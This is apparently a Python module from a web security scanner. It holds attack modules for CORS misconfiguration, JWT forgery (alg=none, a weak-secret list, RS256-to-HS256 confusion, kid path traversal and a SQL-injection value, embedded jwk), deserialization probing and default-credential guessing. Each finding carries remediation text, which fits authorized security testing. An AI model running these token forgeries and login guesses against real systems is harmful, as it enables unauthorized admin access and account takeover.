"""Access-control, authentication, and data-integrity attack modules.

CORS misconfiguration, JWT weaknesses (alg=none / weak HMAC), insecure
deserialization surfaces, and default-credential guessing. All probes use
benign detection canaries and only report what the response demonstrates.
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import re
from urllib.parse import urlencode

from ..attack import AttackContext, AttackModule, register
from ..findings import Evidence, Finding
from ..http_client import HttpClient


def _base(client: HttpClient) -> str:
    return client.base_url.rstrip("/")


# ---------------------------------------------------------------------------
# CORS misconfiguration
# ---------------------------------------------------------------------------

@register
class CORS(AttackModule):
    name = "cors"
    description = "Cross-origin resource sharing misconfiguration (reflected origin + credentials)."
    category = "broken-access-control"
    owasp = ["A01"]
    default_severity = "medium"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        evil = "https://evil.example.com"
        resp = ctx.client.get(base + "/", headers={"Origin": evil})
        if resp is None:
            return findings
        acao = resp.headers.get("Access-Control-Allow-Origin", "")
        acac = resp.headers.get("Access-Control-Allow-Credentials", "")
        reflects_evil = acao == evil or acao == "*"
        credentials = acac.lower() == "true"
        if reflects_evil and credentials:
            findings.append(Finding(confidence="confirmed", 
                title="CORS misconfiguration (any origin + credentials, confirmed)",
                severity="high",
                category="broken-access-control",
                endpoint=base + "/",
                description=(
                    f"Origin `{evil}` was reflected in Access-Control-Allow-Origin "
                    "with Access-Control-Allow-Credentials: true — arbitrary sites can "
                    "read authenticated responses."
                ),
                remediation="Restrict ACAO to an explicit allow-list of trusted origins; never combine a wildcard with credentials.",
                evidence=Evidence(method="GET", url=base + "/", status=resp.status_code,
                                  response_headers=dict(resp.headers)),
                tags=["cors", "broken-access-control"],
            ))
        elif reflects_evil and not credentials:
            findings.append(Finding(
                title="CORS reflects arbitrary origin (suspected)",
                severity="low",
                category="broken-access-control",
                endpoint=base + "/",
                description="Arbitrary Origin is reflected without credentials; lower risk unless credentials are added.",
                remediation="Allow-list trusted origins explicitly.",
                evidence=Evidence(method="GET", url=base + "/", status=resp.status_code,
                                  response_headers=dict(resp.headers)),
                confidence="suspected",
                tags=["cors"],
            ))
        return findings


# ---------------------------------------------------------------------------
# JWT weaknesses
# ---------------------------------------------------------------------------

JWT_RE = re.compile(r"eyJ[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{0,}")
WEAK_SECRETS = ["secret", "password", "changeme", "secretkey", "key", "123456",
                "jwt-secret", "supersecret", "jwt_secret", "mysecret", "test",
                "admin", "default", "secret_key"]
# Paths where an asymmetric public key is commonly exposed.
_PUBKEY_PATHS = [
    "/encryptionkeys/jwt.pub", "/jwt.pub", "/public.pem", "/publickey.pem",
    "/public_key.pem", "/keys/jwt.pub", "/.well-known/jwks.json", "/jwks.json",
    "/api/jwks", "/.well-known/openid-configuration",
]
_PEM_RE = re.compile(rb"-----BEGIN [A-Z ]*PUBLIC KEY-----")


def _b64url_decode(s: str) -> bytes:
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s)


def _b64url_encode(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def _jwt_sign(header: dict, payload: dict, secret: str) -> str:
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    sig = hmac.new(secret.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest()
    return f"{h}.{p}.{_b64url_encode(sig)}"


def _jwt_unsigned(header: dict, payload: dict) -> str:
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    return f"{h}.{p}."


def _b64_to_int(b: str) -> int:
    padded = b + "=" * (-len(b) % 4)
    return int.from_bytes(base64.urlsafe_b64decode(padded), "big")


def _int_to_der(n: int) -> bytes:
    """Minimal DER INTEGER (RSAPublicKey modulus/exponent)."""
    if n == 0:
        return b"\x02\x01\x00"
    b = n.to_bytes((n.bit_length() + 7) // 8, "big")
    if b[0] & 0x80:
        b = b"\x00" + b
    return b"\x02" + bytes([len(b)]) + b


def _der_len(n: int) -> bytes:
    if n < 0x80:
        return bytes([n])
    b = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(b)]) + b


def _pem_from_jwk(n_b64: str, e_b64: str) -> str | None:
    """Build a SubjectPublicKeyInfo PEM from an RSA JWKS (n, e)."""
    try:
        n = _b64_to_int(n_b64)
        e = _b64_to_int(e_b64)
        rsa_seq = b"\x30" + _der_len(
            len(_int_to_der(n)) + len(_int_to_der(e))
        ) + _int_to_der(n) + _int_to_der(e)
        alg_seq = (b"\x30\x0d\x06\x09\x2a\x86\x48\x86\xf7\x0d\x01\x01\x01\x05\x00")
        bit_str = b"\x03" + _der_len(len(rsa_seq) + 1) + b"\x00" + rsa_seq
        spki = b"\x30" + _der_len(len(alg_seq) + len(bit_str)) + alg_seq + bit_str
        pem = base64.b64encode(spki).decode()
        return "-----BEGIN PUBLIC KEY-----\n" + "\n".join(
            pem[i:i + 64] for i in range(0, len(pem), 64)
        ) + "\n-----END PUBLIC KEY-----"
    except Exception:
        return None


def _find_jwts(ctx: AttackContext) -> list[str]:
    found: list[str] = []
    if getattr(ctx, "session", None) is not None and ctx.session.jwt:
        found.append(ctx.session.jwt)
    resp = ctx.client.get(ctx.client.base_url + "/")
    if resp is not None:
        for c in resp.cookies:
            if JWT_RE.match(c.value):
                found.append(c.value)
        found.extend(JWT_RE.findall(resp.text))
    return list(dict.fromkeys(found))


def _fetch_public_key(ctx: AttackContext) -> str | None:
    """Discover an asymmetric public key (PEM file or JWKS)."""
    base = _base(ctx.client)
    for path in _PUBKEY_PATHS:
        r = ctx.client.get(base + path)
        if r is None or r.status_code != 200:
            continue
        text = r.text
        if "-----BEGIN" in text and "PUBLIC KEY-----" in text:
            return text
        try:
            data = r.json()
        except Exception:
            continue
        # JWKS: {"keys":[{"kty":"RSA","n":...,"e":...}]}
        keys = data.get("keys", []) if isinstance(data, dict) else []
        for k in keys:
            if k.get("kty") == "RSA" and k.get("n") and k.get("e"):
                pem = _pem_from_jwk(k["n"], k["e"])
                if pem:
                    return pem
    return None


# Endpoints that prove authentication when a forged token is accepted.
_PROTECTED_ENDPOINTS = ["/api/Users", "/rest/user/whoami", "/api/Challenges",
                        "/rest/admin", "/profile", "/account", "/api/protected"]


@register
class JWT(AttackModule):
    name = "jwt"
    description = "JWT weaknesses: alg=none, weak HMAC secrets, RS256->HS256 algorithm confusion."
    category = "identification-and-authentication"
    owasp = ["A02", "A07"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        tokens = _find_jwts(ctx)
        if not tokens:
            return findings

        # Choose an oracle: an endpoint whose unauthenticated response clearly
        # differs from its authenticated response (e.g. 401 vs 200 + data).
        oracle = None
        for path in _PROTECTED_ENDPOINTS:
            url = f"{base}/{path.lstrip('/')}"
            unauth = ctx.client.get(url)
            if unauth is None:
                continue
            authed = ctx.client.get(url, headers=getattr(ctx, "session", None).auth_headers if ctx.session else {})
            # Oracle is useful when auth changes the outcome.
            if unauth.status_code != 200 or (authed is not None and authed.status_code != unauth.status_code):
                oracle = url
                break
        if oracle is None:
            # Fall back to whoami regardless; it still lets us test forgery.
            oracle = f"{base}/rest/user/whoami"

        # Decode the first token's header/payload as the forge template.
        token = tokens[0]
        parts = token.split(".")
        if len(parts) < 2:
            return findings
        try:
            header = json.loads(_b64url_decode(parts[0]))
            payload = json.loads(_b64url_decode(parts[1]))
        except Exception:
            return findings

        admin_payload = {**payload, "role": "admin", "admin": True}
        if "data" in admin_payload and isinstance(admin_payload["data"], dict):
            admin_payload["data"]["role"] = "admin"

        public_key = None
        if header.get("alg", "").upper().startswith(("RS", "ES", "PS")):
            public_key = _fetch_public_key(ctx)

        # 1. alg=none
        none_tok = _jwt_unsigned({"alg": "none", "typ": "JWT"}, admin_payload)
        if self._accepted(ctx, oracle, none_tok):
            findings.append(Finding(confidence="confirmed", 
                title="JWT alg=none accepted (confirmed)",
                severity="critical",
                category="identification-and-authentication",
                endpoint=oracle,
                description="A token with algorithm `none` (no signature) was accepted on a protected endpoint.",
                remediation="Reject `alg: none`; pin allowed algorithms and verify signatures server-side.",
                evidence=Evidence(method="GET", url=oracle, status=200,
                                  response_headers={}, response_body="accepted"),
                tags=["jwt", "alg-none"],
            ))

        # 2. RS256->HS256 algorithm confusion (requires the public key).
        if public_key:
            confused = _jwt_sign({"alg": "HS256", "typ": "JWT"}, admin_payload, public_key)
            if self._accepted(ctx, oracle, confused):
                findings.append(Finding(confidence="confirmed", 
                    title="JWT algorithm confusion (RS256→HS256, confirmed)",
                    severity="critical",
                    category="identification-and-authentication",
                    endpoint=oracle,
                    description=(
                        "A token signed with the server's PUBLIC key using HS256 was accepted. "
                        "The verifier does not pin the signing algorithm, so an attacker can "
                        "forge arbitrary (admin) tokens with the publicly-available key."
                    ),
                    remediation="Pin the algorithm per key; reject HS256 for keys meant for RS256.",
                    evidence=Evidence(method="GET", url=oracle, status=200,
                                      response_headers={}, response_body="accepted"),
                    tags=["jwt", "algorithm-confusion"],
                ))

        # 3. Weak HMAC secret (HS256).
        for secret in WEAK_SECRETS:
            forged = _jwt_sign({"alg": "HS256", "typ": "JWT"}, admin_payload, secret)
            if self._accepted(ctx, oracle, forged):
                findings.append(Finding(confidence="confirmed", 
                    title="JWT signed with a weak HMAC secret (confirmed)",
                    severity="high",
                    category="identification-and-authentication",
                    endpoint=oracle,
                    description=f"A token forged with the weak secret `{secret}` was accepted.",
                    remediation="Use a strong, high-entropy signing secret and rotate it.",
                    evidence=Evidence(method="GET", url=oracle, status=200,
                                      response_headers={}, response_body="accepted"),
                    tags=["jwt", "weak-secret"],
                ))
                break

        # 4. kid (key id) injection: when the verifier derives the signing key
        # from the `kid` header, the value is attacker-controlled — path
        # traversal to a file with known (empty) contents, or SQL injection in
        # the key-lookup query. Each forged token is signed with the secret the
        # payload forces the verifier to use.
        alg = str(header.get("alg", ""))
        if alg.upper().startswith("HS"):
            kid_attacks = [
                ("../../../../../../dev/null", "", "kid path traversal to /dev/null (empty key)"),
                ("../../dev/null", "", "kid relative traversal to /dev/null (empty key)"),
                ("/dev/null", "", "kid absolute path to /dev/null (empty key)"),
                ("x' UNION SELECT 'secret'--", "secret", "SQL injection in the kid key lookup"),
                ("null", "", "kid 'null' resolved to an empty key"),
            ]
            for kid, secret, why in kid_attacks:
                forged = _jwt_sign({"alg": alg, "typ": "JWT", "kid": kid},
                                   admin_payload, secret)
                if self._accepted(ctx, oracle, forged):
                    findings.append(Finding(confidence="confirmed", 
                        title=f"JWT kid injection — {why} (confirmed)",
                        severity="critical",
                        category="identification-and-authentication",
                        endpoint=oracle,
                        description=(
                            f"A token whose `kid` is `{kid}` was accepted when signed "
                            f"with the forced key — the verifier trusts attacker-controlled "
                            "key identifiers, allowing arbitrary token forgery."
                        ),
                        remediation="Resolve `kid` against a fixed allow-list of key ids; never use it as a filesystem path or SQL value.",
                        evidence=Evidence(method="GET", url=oracle, status=200,
                                          response_headers={}, response_body="accepted"),
                        tags=["jwt", "kid-injection"],
                    ))
                    break

            # 5. jwk header injection: embed our own key in the token and hope
            # the verifier trusts the embedded JWK (CVE-2018-0114 class).
            embedded = "zeroday-embedded-jwk"
            jwk_header = {"alg": "HS256", "typ": "JWT",
                          "jwk": {"kty": "oct", "k": _b64url_encode(embedded.encode())}}
            forged = _jwt_sign(jwk_header, admin_payload, embedded)
            if self._accepted(ctx, oracle, forged):
                findings.append(Finding(confidence="confirmed", 
                    title="JWT jwk header injection — embedded key trusted (confirmed)",
                    severity="critical",
                    category="identification-and-authentication",
                    endpoint=oracle,
                    description=(
                        "A token carrying an attacker-supplied `jwk` header was verified "
                        "with that embedded key — the verifier trusts keys delivered inside "
                        "the token itself, allowing arbitrary token forgery."
                    ),
                    remediation="Never use the token's `jwk` header as the verification key; resolve keys server-side only.",
                    evidence=Evidence(method="GET", url=oracle, status=200,
                                      response_headers={}, response_body="accepted"),
                    tags=["jwt", "jwk-injection"],
                ))
        return findings

    @staticmethod
    def _accepted(ctx: AttackContext, url: str, token: str) -> bool:
        """True when the forged token authenticates on the oracle endpoint."""
        unauth = ctx.client.get(url)
        # NOTE: `requests.Response` is falsy when status >= 400 (its `__bool__`
        # is `.ok`), so use `is None` checks, never truthiness.
        base_status = unauth.status_code if unauth is not None else None
        # Try both transports: Authorization header and token cookie.
        for hdr in ({"Authorization": f"Bearer {token}"}, {"Cookie": f"token={token}"}):
            r = ctx.client.get(url, headers=hdr)
            if r is None:
                continue
            ok_status = 200 <= r.status_code < 300
            if not ok_status:
                continue
            # Reject obvious error bodies.
            body = r.text.lower()
            if re.search(r"unauthori[sz]ed|invalid token|jwt expired|malicious|access denied", body):
                continue
            # Accept if the baseline was non-2xx (auth gated) or the body shows data.
            if base_status is not None and not (200 <= base_status < 300):
                return True
            if '"user"' in body and '"id"' in body:
                return True
        return False


# ---------------------------------------------------------------------------
# Insecure deserialization surface
# ---------------------------------------------------------------------------

PICKLE_BLOB = base64.b64encode(b"\x80\x04\x95\x10\x00\x00\x00\x00\x00\x00\x00.").decode()
DESERIAL_ERRORS = [
    r"pickle", r"unpickle", r"ObjectInputStream", r"java\.io\.Object",
    r"InvalidClassException", r"unserialize", r"ClassNotFoundException",
    r"InvalidOperationException.*Serialization", r"BinaryFormatter",
]


@register
class Deserialization(AttackModule):
    name = "deserialization"
    description = "Insecure deserialization surface (pickle/Java/.NET error leakage)."
    category = "software-and-data-integrity"
    owasp = ["A08"]
    default_severity = "medium"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        for sink in ctx.surface:
            url = f"{base}{sink['path']}"
            resp = ctx.client.post(url, data=PICKLE_BLOB, headers={"Content-Type": "application/octet-stream"})
            if resp is None:
                continue
            for pattern in DESERIAL_ERRORS:
                if re.search(pattern, resp.text, re.I):
                    findings.append(Finding(
                        title="Insecure deserialization surface",
                        severity="high",
                        category="software-and-data-integrity",
                        endpoint=url,
                        description=(
                            f"A serialized-object blob produced a deserialization error "
                            f"matching `{pattern}` — the endpoint unpickles/unserializes input."
                        ),
                        remediation="Never deserialize untrusted input; use safe formats (JSON) and integrity checks.",
                        evidence=Evidence(method="POST", url=url, status=resp.status_code,
                                          response_headers=dict(resp.headers), response_body=resp.text),
                        confidence="confirmed",
                        tags=["deserialization", "a08"],
                    ))
                    break
        return findings


# ---------------------------------------------------------------------------
# Default credentials
# ---------------------------------------------------------------------------

DEFAULT_CREDS = [
    ("admin", "admin"), ("admin", "password"), ("admin", "admin123"),
    ("admin", "123456"), ("root", "root"), ("test", "test"),
    ("guest", "guest"), ("admin", ""),
]
AUTH_COOKIE_RE = re.compile(r"session|token|auth|sid|jwt", re.I)


@register
class DefaultCreds(AttackModule):
    name = "default_credentials"
    description = "Default/weak credential guessing against discovered login forms."
    category = "identification-and-authentication"
    owasp = ["A07"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        forms = [s for s in ctx.surface if s["method"] in ("POST", "post") and s["params"]]
        if not forms:
            return findings
        for form in forms[:5]:
            url = f"{base}{form['path']}"
            user_field = next((p for p in form["params"] if re.search(r"user|email|name|login", p, re.I)), form["params"][0])
            pass_field = next((p for p in form["params"] if re.search(r"pass|pwd|secret", p, re.I)), None)
            for user, pw in DEFAULT_CREDS:
                data = {user_field: user}
                if pass_field:
                    data[pass_field] = pw
                resp = ctx.client.post(url, data=data)
                if resp is None:
                    continue
                cookies = [c.name for c in resp.cookies]
                is_auth = any(AUTH_COOKIE_RE.search(c) for c in cookies)
                body_ok = re.search(r"welcome|dashboard|logged ?in|success", resp.text, re.I)
                redirect_ok = resp.status_code in (301, 302, 303) and "login" not in resp.headers.get("Location", "").lower()
                if is_auth or (body_ok and "invalid" not in resp.text.lower()) or redirect_ok:
                    findings.append(Finding(confidence="confirmed", 
                        title="Default/weak credentials accepted (confirmed)",
                        severity="critical",
                        category="identification-and-authentication",
                        endpoint=url,
                        description=f"Credentials `{user}` / `{pw!r}` authenticated successfully.",
                        remediation="Enforce strong passwords and lock out known default credentials.",
                        evidence=Evidence(method="POST", url=url, status=resp.status_code,
                                          response_headers=dict(resp.headers), response_body=resp.text[:400]),
                        tags=["default-credentials", "a07"],
                    ))
                    break
        return findings
